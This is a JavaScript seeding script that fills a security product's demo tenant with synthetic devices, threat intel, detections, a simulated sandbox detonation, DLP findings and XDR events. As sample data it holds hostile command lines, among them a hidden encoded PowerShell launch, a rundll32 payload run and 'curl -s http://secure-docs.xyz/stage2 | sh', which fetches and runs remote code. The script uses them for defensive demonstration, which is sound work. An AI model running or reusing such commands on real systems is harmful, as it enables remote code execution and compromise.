/**
 * Demo seeding.
 *
 * Creates one realistic tenant with:
 *   - an owner account (plus an analyst when DEMO_ANALYST_EMAIL/PASSWORD are set),
 *   - a fleet of enrolled devices (with agent keys printed to the console),
 *   - ~2 weeks of scenario-driven telemetry that flows through the REAL ingest
 *     pipeline (so detections are produced by the engine, not fabricated),
 *   - intel indicators, incidents, a playbook and an agent policy.
 *
 * Refuses to run in production (config.loadConfig throws if SEED_DEMO_DATA=1).
 * Idempotent: re-running detects the existing tenant and skips creation.
 */
import { hashPassword } from '../api/lib/password.js';
import { generateSecret } from '../api/lib/totp.js';
import { SCENARIOS, sha } from './scenarios.js';
import { normalizeEvent } from '../api/lib/normalize.js';
import { DetectionEngine } from '../api/detection/engine.js';

const FLEET = [
  { hostname: 'FIN-WS-014', platform: 'windows', group: 'finance', risk: 78, criticality: 'high' },
  { hostname: 'APP-SRV-03', platform: 'windows', group: 'servers', risk: 92, criticality: 'crown_jewel' },
  { hostname: 'HR-LT-022', platform: 'windows', group: 'hr', risk: 55, criticality: 'standard' },
  { hostname: 'web-01', platform: 'linux', group: 'servers', risk: 84, criticality: 'critical' },
  { hostname: 'DEV-WS-07', platform: 'windows', group: 'engineering', risk: 12, criticality: 'standard' },
  { hostname: 'MKT-MAC-04', platform: 'macos', group: 'marketing', risk: 22, criticality: 'low' },
  { hostname: 'DC-01', platform: 'windows', group: 'servers', risk: 40, criticality: 'crown_jewel' },
  { hostname: 'OPS-LT-11', platform: 'windows', group: 'operations', risk: 33, criticality: 'standard' },
];

export async function seedDemo({ db, config, cryptoBox, app }) {
  const slug = config.demo.tenantSlug;
  const existing = await db.query('select id from tenants where slug = $1', [slug]);
  if (existing.rows.length > 0) {
    return { tenantSlug: slug, skipped: true, events: 0, devices: 0 };
  }

  const tenant = await db.query(
    `insert into tenants (slug, name, plan, region, max_devices, max_seats, telemetry_retention_days)
     values ($1,$2,'enterprise','me',50000,1000,730) returning id`,
    [slug, config.demo.tenantName]
  );
  const tenantId = tenant.rows[0].id;

  // ---------------------------------------------------------------- users ---
  // Only the accounts the operator explicitly configures are created. No demo
  // account exists with a password compiled into the product — a fake user
  // with a known password must never be able to appear in a real environment.
  const adminPassword = config.demo.password;
  const owner = await db.query(
    `insert into users (email, password_hash, display_name, mfa_enabled, mfa_secret_enc)
     values ($1,$2,$3,false,null) returning id`,
    [config.demo.email, await hashPassword(adminPassword), 'SOC Administrator']
  );
  let analystId = owner.rows[0].id;
  if (config.demo.analystEmail && config.demo.analystPassword) {
    const analyst = await db.query(
      `insert into users (email, password_hash, display_name) values ($1,$2,$3) returning id`,
      [config.demo.analystEmail, await hashPassword(config.demo.analystPassword), config.demo.analystName ?? 'Demo Analyst']
    );
    analystId = analyst.rows[0].id;
    await db.query(
      `insert into memberships (tenant_id, user_id, role) values ($1,$2,'analyst')`,
      [tenantId, analystId]
    );
  }
  await db.query(
    `insert into memberships (tenant_id, user_id, role) values ($1,$2,'owner')`,
    [tenantId, owner.rows[0].id]
  );
  await db.query(`insert into subscriptions (tenant_id, plan, status, seats, devices) values ($1,'enterprise','active',2,0)`, [tenantId]);
  await db.query(
    `insert into entitlements (tenant_id, feature, enabled, limits) values
     ($1,'advanced_detection',true,'{}'),
     ($1,'soar_playbooks',true,'{}'),
     ($1,'compliance_frameworks',true,'{"frameworks":4}'),
     ($1,'api_access',true,'{"rpm":600}')`,
    [tenantId]
  );

  // -------------------------------------------------------------- devices ---
  const devices = [];
  for (const [i, spec] of FLEET.entries()) {
    const dev = await db.query(
      `insert into devices (tenant_id, device_key, hostname, platform, os_version, architecture, agent_version,
                            group_name, tags, status, risk_score, posture_score, last_seen_at, last_ip)
       values ($1,$2,$3,$4,$5,'x64','2.4.1',$6,$7,'online',$8,$9, now() - ($10::int * interval '1 minute'), $11)
       returning id, hostname, platform, risk_score`,
      [
        tenantId, `dev-${slug}-${i + 1}`, spec.hostname, spec.platform,
        spec.platform === 'windows' ? 'Windows 11 23H2' : spec.platform === 'macos' ? 'macOS 15.1' : 'Ubuntu 24.04',
        spec.group, [spec.group, 'demo'], spec.risk, Math.max(20, 100 - spec.risk), i * 3, `10.20.${i}.15`,
      ]
    );
    devices.push(dev.rows[0]);
    await db.query(
      `insert into asset_context (tenant_id, device_id, criticality, department, data_classification)
       values ($1,$2,$3,$4,$5)`,
      [tenantId, dev.rows[0].id, spec.criticality, spec.group, spec.criticality === 'crown_jewel' ? 'restricted' : 'internal']
    );
  }

  // ---------------------------------------------------------------- intel ---
  const feed = await db.query(
    `insert into intel_feeds (tenant_id, name, kind, source, confidence, ttl_hours)
     values ($1,'abuse.ch Feodo Tracker','ip','abuse.ch',85,48) returning id`,
    [tenantId]
  );
  await db.query(
    `insert into intel_indicators (tenant_id, feed_id, kind, value, value_norm, confidence, severity, family, source, score)
     values ($1,$2,'ip','185.220.101.12','185.220.101.12',90,'critical','tor_exit','abuse.ch',80),
            ($1,$2,'ip','45.155.205.233','45.155.205.233',85,'high','cobalt_strike','abuse.ch',75),
            ($1,$2,'ip','91.240.118.42','91.240.118.42',88,'high','linux_rat','abuse.ch',70),
            ($1,$2,'domain','cdn-update-sync.xyz','cdn-update-sync.xyz',80,'high','cobalt_strike','abuse.ch',75)`,
    [tenantId, feed.rows[0].id]
  );
  await db.query(
    `insert into intel_indicators (tenant_id, kind, value, value_norm, confidence, severity, family, source, score)
     values ($1,'sha256',$2,$2,95,'critical','ransomware_dropper','internal',95)`,
    [tenantId, sha('dropper-docm')]
  );

  // ------------------------------------------------------------ telemetry ---
  // Run scenarios through the real pipeline shape (normalize → detect → insert).
  const engine = new DetectionEngine();
  const now = new Date();
  const plans = [
    { scenario: 'phishing-to-ransomware', device: 'FIN-WS-014', hoursAgo: 30 },
    { scenario: 'credential-theft', device: 'APP-SRV-03', hoursAgo: 26 },
    { scenario: 'defense-evasion', device: 'HR-LT-022', hoursAgo: 22 },
    { scenario: 'linux-webshell', device: 'web-01', hoursAgo: 18 },
    { scenario: 'benign', device: 'DEV-WS-07', hoursAgo: 14 },
    { scenario: 'benign', device: 'MKT-MAC-04', hoursAgo: 10 },
  ];

  let eventCount = 0;
  let detectionCount = 0;
  const createdDetections = [];

  for (const plan of plans) {
    const device = devices.find((d) => d.hostname === plan.device);
    const base = new Date(now.getTime() - plan.hoursAgo * 3600_000);
    const raw = SCENARIOS[plan.scenario](base, { hostname: plan.device });

    for (const rawEvent of raw) {
      const ev = normalizeEvent(rawEvent, { defaultPlatform: device.platform });
      ev.device = { ...ev.device, id: device.id, platform: device.platform };
      ev.host = { ...ev.host, hostname: device.hostname };
      // intel annotation (same effect as ingest)
      for (const ind of await db.query(
        `select kind, value_norm, severity from intel_indicators where tenant_id = $1`, [tenantId]
      ).then((r) => r.rows)) {
        const ip = ev.network?.destination?.ip;
        const host = ev.network?.destination?.host ?? ev.dns?.query;
        const hash = ev.file?.sha256 ?? ev.process?.sha256;
        if ((ind.kind === 'ip' && ip === ind.value_norm) || (ind.kind === 'domain' && host === ind.value_norm) || (ind.kind === 'sha256' && hash === ind.value_norm)) {
          if (ev.network?.destination) ev.network.destination.threat = { intel_match: true };
          if (ev.file) ev.file.threat = { intel_match: true };
        }
      }

      const inserted = await db.query(
        `insert into telemetry_events (tenant_id, device_id, event_type, severity, occurred_at, correlation_id, data, techniques, event_uid)
         values ($1,$2,$3,$4,$5,$6,$7::jsonb,$8::text[],$9) returning id`,
        [tenantId, device.id, ev.event_type, ev.severity, ev.occurred_at, ev.correlation_id ?? null,
         JSON.stringify({ host: ev.host, process: ev.process, file: ev.file, network: ev.network, registry: ev.registry,
           dns: ev.dns, user: ev.user, service: ev.service, auth: ev.auth }), ev.techniques, ev.event_uid]
      );
      eventCount++;

      const produced = engine.evaluate(ev, { platform: device.platform, deviceId: device.id, tenantId });
      for (const det of produced) {
        if (det.suppressed) continue;
        const row = await db.query(
          `insert into detections (tenant_id, device_id, rule_id, rule_name, severity, category, description,
             techniques, tags, event_type, event_uid, occurred_at, evidence, correlated, correlation, dedupe_key)
           values ($1,$2,$3,$4,$5,$6,$7,$8::text[],$9::text[],$10,$11,$12,$13::jsonb,$14,$15::jsonb,$16)
           on conflict (tenant_id, dedupe_key) do nothing
           returning id, rule_name, severity, techniques`,
          [tenantId, device.id, det.rule_id, det.rule_name, det.severity, det.category, det.description,
           det.techniques, det.tags, det.event_type, det.event_uid, det.occurred_at,
           JSON.stringify(det.evidence), det.correlated, det.correlation ? JSON.stringify(det.correlation) : null, det.id]
        );
        if (row.rows.length > 0) {
          detectionCount++;
          createdDetections.push({ ...row.rows[0], deviceId: device.id });
        }
      }
    }
  }

  // ------------------------------------------------------------ incidents ---
  const critical = createdDetections.filter((d) => ['critical', 'high'].includes(d.severity)).slice(0, 3);
  for (const [i, det] of critical.entries()) {
    const inc = await db.query(
      `insert into incidents (tenant_id, number, title, summary, severity, status, affected_devices, techniques,
                              priority, sla_response_due, sla_resolve_due, assignee_id)
       values ($1,$2,$3,$4,$5,$6,$7::uuid[],$8::text[],$9, now() - interval '2 hours', now() + interval '6 hours', $10)
       returning id, number`,
      [tenantId, i + 1, `[${det.severity.toUpperCase()}] ${det.rule_name}`,
       'Detected by the BECETTI detection engine on live endpoint telemetry.', det.severity,
       i === 0 ? 'investigating' : 'open', [det.deviceId], det.techniques, det.severity === 'critical' ? 1 : 2,
       analystId]
    );
    await db.query('update detections set incident_id = $2, status = $3 where id = $1', [det.id, inc.rows[0].id, 'in_progress']);
    await db.query(
      `insert into incident_events (tenant_id, incident_id, actor_type, kind, detail) values ($1,$2,'system','detection_linked',$3::jsonb)`,
      [tenantId, inc.rows[0].id, JSON.stringify({ detectionId: det.id, ruleName: det.rule_name })]
    );
  }

  // ------------------------------------------------------- posture checks ---
  const postureMatrix = [
    { id: 'defender_realtime', title: 'Real-time protection enabled', weight: 20 },
    { id: 'backup_configured', title: 'System backup configured', weight: 15 },
    { id: 'disk_encryption', title: 'Disk encryption (BitLocker) active', weight: 20 },
    { id: 'patch_level', title: 'OS patched within 30 days', weight: 15 },
    { id: 'firewall_enabled', title: 'Host firewall enabled', weight: 15 },
    { id: 'mfa_endpoint', title: 'Endpoint sign-in protected by MFA', weight: 15 },
  ];
  for (const [i, device] of devices.entries()) {
    for (const c of postureMatrix) {
      const failing = (i + c.id.length) % 4 === 0;
      await db.query(
        `insert into posture_checks (tenant_id, device_id, check_id, title, status, severity, weight, detail, remediation)
         values ($1,$2,$3,$4,$5,'high',$6,$7::jsonb,$8)`,
        [tenantId, device.id, c.id, c.title, failing ? 'fail' : 'pass', c.weight,
         JSON.stringify({ evaluatedBy: 'becetti-agent', value: failing ? 'not compliant' : 'compliant' }),
         failing ? 'Review device policy in BECETTI console → Devices → Policies.' : null]
      );
    }
  }

  // ------------------------------------------------- frontier capabilities ---
  //
  // Seeded so a fresh install demonstrates each capability with real data
  // rather than an empty screen. Everything here is labelled demo data: the
  // detonation engine is `simulated`, and the DLP excerpts are synthetic.
  const { BUILTIN_RULES } = await import('../api/services/ai-dlp-service.js');

  for (const rule of BUILTIN_RULES) {
    await db.query(
      `insert into ai_dlp_rules (tenant_id, name, kind, pattern, category, severity, action, enabled, builtin)
       values ($1,$2,$3,$4,$5,$6,$7,true,true)`,
      [tenantId, rule.name, rule.kind, rule.pattern ?? '', rule.category, rule.severity, rule.action]
    );
  }

  const dlpFindings = [
    ['m.saleh', 'chatgpt.com', 'credentials', 'critical', 'blocked', 'my aws key is AKIAIO**************', 1, 40],
    ['n.rahman', 'chatgpt.com', 'source_code', 'high', 'blocked', 'const billing = { apiKey: "sk-live_**************" }', 2, 130],
    ['h.aziz', 'gemini.google.com', 'personal_data', 'high', 'warned', 'patient 4417… national id 78**********', 3, 320],
    ['r.khan', 'claude.ai', 'financial', 'medium', 'allowed', 'Q3 revenue 4111**********1111', 1, 600],
    ['a.noor', 'copilot.microsoft.com', 'trade_secret', 'critical', 'blocked', 'INTERNAL ONLY: the extrusion recipe is **************', 1, 900],
  ];
  for (const [user, dest, category, severity, action, excerpt, count, minutesAgo] of dlpFindings) {
    await db.query(
      `insert into ai_dlp_events (tenant_id, device_id, user_name, destination, category, severity, action_taken, excerpt, match_count, occurred_at)
       values ($1,$2,$3,$4,$5,$6,$7,$8,$9, now() - ($10::int * interval '1 minute'))`,
      [tenantId, devices[0].id, user, dest, category, severity, action, excerpt, count, minutesAgo]
    );
  }

  // A malicious sample that has already been detonated, with its rule.
  const job = await db.query(
    `insert into detonation_jobs
       (tenant_id, device_id, sha256, file_name, file_size, file_type, status, verdict, score, engine, os_version,
        duration_ms, behaviour, iocs, started_at, completed_at, requested_by)
     values ($1,$2,$3,'Invoice_Nov.docm',184320,'docm','completed','malicious',92,'simulated','Windows 11 23H2',60000,
             $4::jsonb,$5::jsonb, now() - interval '3 hours', now() - interval '3 hours' + interval '60 seconds', $6)
     returning id`,
    [tenantId, devices[0].id, 'e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855',
      JSON.stringify({
        processes: [{ name: 'WINWORD.EXE', commandLine: 'WINWORD.EXE /n Invoice_Nov.docm' },
          { name: 'powershell.exe', commandLine: 'powershell -nop -w hidden -enc SQBFAFgA' },
          { name: 'rundll32.exe', commandLine: 'rundll32.exe C:\\Users\\Public\\upd.dll,Run' }],
        files: [{ path: 'C:\\Users\\Public\\upd.dll' }, { path: 'C:\\Windows\\Temp\\stg2.bin' }],
        network: [{ remoteIp: '185.220.101.44', port: 443 }, { domain: 'cdn-update-sync.xyz' }],
        registry: [{ key: 'HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater' }],
      }),
      JSON.stringify({ domains: ['cdn-update-sync.xyz'], ips: ['185.220.101.44'], files: ['C:\\Users\\Public\\upd.dll'] }),
      owner.rows[0].id]
  );

  await db.query(
    `insert into generated_rules (tenant_id, job_id, name, source, status, rationale, false_positive_risk, reviewed_by, reviewed_at)
     values ($1,$2,'becetti_auto_demo_invoice_docm',$3,'deployed',$4,'low',$5, now() - interval '2 hours')`,
    [tenantId, job.rows[0].id,
      `rule becetti_auto_demo_invoice_docm\n{\n    meta:\n        description = "Auto-generated from Invoice_Nov.docm behaviour"\n        author = "BECETTI sandbox"\n    strings:\n        $s1 = "cdn-update-sync.xyz" ascii\n        $s2 = "C:\\\\Users\\\\Public\\\\upd.dll" ascii\n        $s3 = "upd.dll,Run" ascii\n    condition:\n        2 of them\n}`,
      'Written from three distinct strings seen in the sandbox; deployed to all endpoints after review.',
      owner.rows[0].id]
  );

  // Red-team runs: a baseline that shows one hole still open.
  const scenarios = await db.query(
    `select id, key, name from red_team_scenarios where tenant_id is null order by key`
  );
  for (const [i, scenario] of scenarios.rows.entries()) {
    const failed = i % 3 === 0; // a third of paths still open
    await db.query(
      `insert into red_team_runs
         (tenant_id, scenario_id, scenario_key, status, attack_succeeded, path, detections_fired, findings, severity,
          started_by, started_at, completed_at)
       values ($1,$2,$3,'completed',$4,$5::jsonb,$6,$7::jsonb,'high',$8, now() - ($9::int * interval '1 hour'), now() - ($9::int * interval '1 hour') + interval '4 seconds')`,
      [tenantId, scenario.id, scenario.key, failed,
        JSON.stringify([
          { description: 'Simulated technique against tenant configuration', result: 'checked' },
          { description: 'Endpoint policy coverage verified', result: failed ? 'gap found' : 'covered' },
        ]),
        failed ? 0 : 2,
        JSON.stringify(failed ? [{
          title: 'No policy blocks this technique',
          remediation: 'Enable the matching hardening policy under Policies, then re-run this scenario.',
        }] : []),
        owner.rows[0].id, 20 - i]
    );
  }

  // Deepfake verdicts, including one that should worry someone.
  const deepfakes = [
    ['Zoom', 'audio', 'likely_synthetic', 0.8,
      { spectralFlatness: 0.55, pitchJitter: 0.003, shimmer: 0.012, formantDiscontinuity: 0.09, breathPresence: 0.01 }, 94, 55],
    ['Teams', 'video', 'uncertain', 0.43, { microMotion: 0.0035, blinkRate: 0.06, lipSyncCorrelation: 0.5 }, 210, 300],
    ['Zoom', 'audio', 'likely_genuine', 0.0,
      { spectralFlatness: 0.31, pitchJitter: 0.024, shimmer: 0.058, formantDiscontinuity: 0.04, breathPresence: 0.14 }, 480, 900],
  ];
  for (const [application, kind, verdict, confidence, features, duration, minutesAgo] of deepfakes) {
    await db.query(
      `insert into deepfake_events (tenant_id, device_id, application, media_kind, verdict, confidence, features, duration_seconds, occurred_at)
       values ($1,$2,$3,$4,$5,$6,$7::jsonb,$8, now() - ($9::int * interval '1 minute'))`,
      [tenantId, devices[1].id, application, kind, verdict, confidence, JSON.stringify(features), duration, minutesAgo]
    );
  }

  // A post-quantum vault key, so the readiness statement is not a lie.
  const { generateKeyPair } = await import('../api/services/pqc-service.js');
  const pair = generateKeyPair({ cryptoBox, algorithm: 'ML-KEM-768' });
  await db.query(
    `insert into pqc_keys (tenant_id, algorithm, purpose, public_key, secret_key_enc)
     values ($1,'ML-KEM-768','vault',$2,$3)`,
    [tenantId, pair.publicKey, pair.secretKeyEnc]
  );

  // XDR: three sources and the exact story the product promises — a phish,
  // a click, and the payload running on the CFO's laptop.
  const m365 = await db.query(
    `insert into xdr_sources (tenant_id, kind, name, secret_enc, event_count, last_event_at, created_by)
     values ($1,'microsoft365','Contoso M365',$2,3, now() - interval '25 minutes', $3) returning id`,
    [tenantId, cryptoBox.encrypt('xdr_demo_m365_secret'), owner.rows[0].id]
  );
  const gws = await db.query(
    `insert into xdr_sources (tenant_id, kind, name, secret_enc, event_count, last_event_at, created_by)
     values ($1,'google_workspace','Engineering Workspace',$2,0, null, $3) returning id`,
    [tenantId, cryptoBox.encrypt('xdr_demo_gws_secret'), owner.rows[0].id]
  );
  await db.query(
    `insert into xdr_sources (tenant_id, kind, name, secret_enc, event_count, last_event_at, created_by)
     values ($1,'linux_host','Build server (linux-bld-01)',$2,1, now() - interval '20 minutes', $3)`,
    [tenantId, cryptoBox.encrypt('xdr_demo_linux_secret'), owner.rows[0].id]
  );

  const xdrStory = [
    ['email_delivery', 'high', 'evil-invoices@secure-docs.xyz', 'cfo@contoso.ae', null, 'cfo@contoso.ae', '185.220.101.44',
      { subject: 'Urgent: November invoice needs payment today', threatType: 'Phish', delivered: true, operation: 'MessageDelivered' }, 32],
    ['email_click', 'high', 'cfo@contoso.ae', 'http://secure-docs.xyz/invoice', null, 'cfo@contoso.ae', '10.20.3.15',
      { operation: 'ClickURL', url: 'http://secure-docs.xyz/invoice', blocked: false }, 29],
    ['endpoint_process', 'high', 'cfo@contoso.ae', 'Invoice_Nov.docm', 'FIN-CFO-LAPTOP', 'cfo@contoso.ae', null,
      { process: 'WINWORD.EXE' }, 27],
    ['identity_signin', 'medium', null, 'Outlook Web', null, 'it.admin@contoso.ae', '81.14.22.9',
      { result: 'failure', app: 'Outlook Web', operation: 'UserLoginFailed' }, 18],
    ['identity_signin', 'medium', null, 'Outlook Web', null, 'it.admin@contoso.ae', '81.14.22.11',
      { result: 'failure', app: 'Outlook Web', operation: 'UserLoginFailed' }, 17],
    ['identity_signin', 'medium', null, 'Outlook Web', null, 'it.admin@contoso.ae', '81.14.22.13',
      { result: 'failure', app: 'Outlook Web', operation: 'UserLoginFailed' }, 16],
    ['identity_signin', 'info', null, 'Outlook Web', null, 'it.admin@contoso.ae', '94.200.7.4',
      { result: 'success', app: 'Outlook Web', operation: 'UserLoggedIn' }, 14],
    ['linux_process', 'medium', 'deploy', 'curl -s http://secure-docs.xyz/stage2 | sh', 'linux-bld-01', null, '10.20.9.4',
      { process: 'curl', command: 'curl -s http://secure-docs.xyz/stage2 | sh' }, 26],
  ];
  for (const [category, severity, actor, target, hostname, email, ip, detail, minutesAgo] of xdrStory) {
    await db.query(
      `insert into xdr_events (tenant_id, source_id, category, severity, actor, target, hostname, user_email, source_ip, detail, occurred_at)
       values ($1,$2,$3,$4,$5,$6,$7,$8,$9,$10::jsonb, now() - ($11::int * interval '1 minute'))`,
      [tenantId, m365.rows[0].id, category, severity, actor, target, hostname, email, ip, JSON.stringify(detail), minutesAgo]
    );
  }

  // Seed the two stories the correlation engine will find, so the console
  // shows a narrative on first login rather than an empty screen. They carry
  // the same pivot and ordered story that the live engine produces.
  const seededEvents = await db.query(
    `select id, category, target, hostname, user_email, source_ip, occurred_at
       from xdr_events where tenant_id = $1 order by occurred_at asc`, [tenantId]
  );
  const byCategory = (cat, email) => seededEvents.rows.filter(
    (e) => e.category === cat && (!email || e.user_email === email)
  );
  const phish = byCategory('email_delivery')[0];
  const click = byCategory('email_click')[0];
  const exec = byCategory('endpoint_process')[0];
  const failures = byCategory('identity_signin').filter((e) => e.user_email === 'it.admin@contoso.ae').slice(0, 3);
  const success = byCategory('identity_signin').filter(
    (e) => e.user_email === 'it.admin@contoso.ae'
  ).slice(-1)[0];

  if (phish && exec) {
    const story = [
      { at: phish.occurred_at, source: 'email', text: `Suspicious message reached ${phish.user_email} (Phish)` },
    ];
    const ids = [phish.id];
    if (click) { story.push({ at: click.occurred_at, source: 'email', text: `Link opened: ${click.target}` }); ids.push(click.id); }
    story.push({ at: exec.occurred_at, source: 'endpoint', text: `${exec.target} started on ${exec.hostname}` });
    ids.push(exec.id);

    await db.query(
      `insert into xdr_correlations (tenant_id, kind, title, severity, story, event_ids, pivot, created_at)
       values ($1,'phishing_to_execution',$2,'critical',$3::jsonb,$4::bigint[],$5, now() - interval '26 minutes')`,
      [tenantId, `Likely phishing payload ran on ${exec.hostname ?? 'an endpoint'}`, JSON.stringify(story), ids, phish.user_email]
    );
  }

  if (failures.length === 3 && success) {
    await db.query(
      `insert into xdr_correlations (tenant_id, kind, title, severity, story, event_ids, pivot, created_at)
       values ($1,'credential_attack',$2,'high',$3::jsonb,$4::bigint[],$5, now() - interval '13 minutes')`,
      [tenantId, 'Sign-in attack on it.admin@contoso.ae followed by a success',
        JSON.stringify([
          { at: failures[0].occurred_at, source: 'identity', text: '3 failed sign-ins from 3 addresses' },
          { at: success.occurred_at, source: 'identity', text: `Successful sign-in from ${success.source_ip}` },
        ]),
        [...failures.map((f) => f.id), success.id], 'it.admin@contoso.ae']
    );
  }

  // --------------------------------------------------------- saved hunt ---
  const nlExamples = [
    ['Phishing payloads that ran after a click', 'Show me endpoints where a phishing email was followed by a process start'],
    ['Accounts under sign-in attack', 'failed logons per host over the last 24 hours'],
  ];
  for (const [name, question] of nlExamples) {
    await db.query(
      `insert into saved_hunts (tenant_id, name, description, query, created_by)
       values ($1,$2,$3,$4,$5)`,
      [tenantId, name, `Natural-language question: "${question}"`,
        JSON.stringify({ question, source: 'natural_language' }), owner.rows[0].id]
    );
  }

  // ------------------------------------------- commercial and access (014) ---
  //
  // Demo data for the four screens added in segment 2. It is deliberately
  // *realistic rather than perfect*: one rollout has a failed device, one CVE
  // stays open, and one access decision is denied. A demo where everything is
  // green teaches the operator nothing and hides the screens' purpose.

  // Usage: a plausible ramp over the past 30 days so the chart has a shape.
  for (let daysAgo = 29; daysAgo >= 0; daysAgo -= 1) {
    const ramp = 6 + Math.round((29 - daysAgo) / 6);
    await db.query(
      `insert into usage_meters (tenant_id, meter, day, peak)
       values ($1,'devices', current_date - $2::int, $3)
       on conflict (tenant_id, meter, day) do update set peak = greatest(usage_meters.peak, excluded.peak)`,
      [tenantId, daysAgo, Math.min(ramp, devices.length)]
    );
  }

  // Branding stays default so the demo shows the platform look; a partner build
  // would seed its own row here.

  // Patch catalogue: one bulletin that is being rolled out and one that is not
  // yet, so the exposure list has a genuine open CVE.
  // patch_catalog is vendor-wide data, not tenant data: a Windows bulletin is
  // the same bulletin for every customer, so it deliberately has no tenant_id.
  const bulletins = await db.query(
    `insert into patch_catalog (identifier, platform, title, severity, cves, requires_reboot, released_at)
     values
       ('KB5040442','windows','Cumulative update for Windows 11 23H2','critical','{CVE-2024-38080,CVE-2024-38112}',true, current_date - 9),
       ('KB5039212','windows','Servicing stack update','important','{}',false, current_date - 21)
     returning id, identifier, severity`
  );

  const criticalBulletin = bulletins.rows.find((b) => b.severity === 'critical');
  if (criticalBulletin) {
    const rollout = await db.query(
      `insert into patch_rollouts (tenant_id, patch_id, name, status, maintenance_start, maintenance_end, target_filter, created_by)
       values ($1,$2,'August critical update','running','22:00','04:00','{"groups":["Workstations"]}'::jsonb,$3)
       returning id`,
      [tenantId, criticalBulletin.id, owner.rows[0].id]
    );
    const rolloutId = rollout.rows[0].id;

    // Most devices verified, one still downloading, one failed — a real fleet.
    const stateByIndex = ['verified', 'verified', 'verified', 'verified', 'installed', 'downloading', 'failed'];
    for (let i = 0; i < devices.length; i += 1) {
      await db.query(
        `insert into patch_deployments (tenant_id, rollout_id, device_id, state, failure_reason, updated_at)
         values ($1,$2,$3,$4,$5, now() - interval '2 days')`,
        [tenantId, rolloutId, devices[i].id, stateByIndex[i] ?? 'pending',
          stateByIndex[i] === 'failed' ? 'Installer exited with 0x80070005 (access denied).' : null]
      );
    }
  }

  // The second bulletin has no rollout at all, which is why its exposure stays
  // open on every device in the demo.
  const importantBulletin = bulletins.rows.find((b) => b.severity === 'important');
  void importantBulletin;

  // ZTNA: two internal applications and a policy set that is close to, but not
  // quite, working for one device — the same situation a real rollout starts in.
  const apps = await db.query(
    `insert into ztna_applications (tenant_id, name, hostname, port, protocol, criticality)
     values
       ($1,'Payroll','payroll.internal',443,'https','crown_jewel'),
       ($1,'Finance file share','fs01.finance.internal',445,'smb','sensitive')
     returning id, name`,
    [tenantId]
  );
  const payroll = apps.rows.find((a) => a.name === 'Payroll');

  if (payroll) {
    await db.query(
      `insert into ztna_policies (tenant_id, name, application_id, priority, action, conditions, enabled)
       values
         ($1,'Quarantined devices never reach payroll',$2,10,'deny','{"require":["noActiveCritical"],"maxRiskScore":79}'::jsonb,true),
         ($1,'Healthy payroll access',$2,100,'allow','{"require":["diskEncrypted","realTimeProtected"]}'::jsonb,true)`,
      [tenantId, payroll.id]
    );

    // One logged decision, denied because that endpoint has two critical
    // detections outstanding — the access screen must show a denial, not only
    // the happy path.
    const risky = devices.find((d) => Number(d.risk_score) >= 70) ?? devices[devices.length - 1];
    await db.query(
      `insert into ztna_decisions (tenant_id, application_id, device_id, user_id, decision, reason, posture, policy_id, decided_at)
       select $1,$2,$3,$4,'deny',
              'Denied by policy "Quarantined devices never reach payroll": 2 critical detection(s) are unresolved.',
              '{"enrolled":true,"agentFresh":true,"diskEncrypted":true,"realTimeProtected":true,"noActiveCritical":false,"osSupported":true,"firewallOn":true}'::jsonb,
              (select id from ztna_policies where tenant_id = $1 and action = 'deny' limit 1),
              now() - interval '2 hours'
       where exists (select 1 from devices where id = $3)`,
      [tenantId, payroll.id, risky?.id, owner.rows[0].id]
    );
  }

  // -------------------------------------------------------------- results ---
  return {
    tenantSlug: slug,
    tenantId,
    email: config.demo.email,
    password: adminPassword,
    devices: devices.length,
    events: eventCount,
    detections: detectionCount,
    incidents: critical.length,
    skipped: false,
  };
}
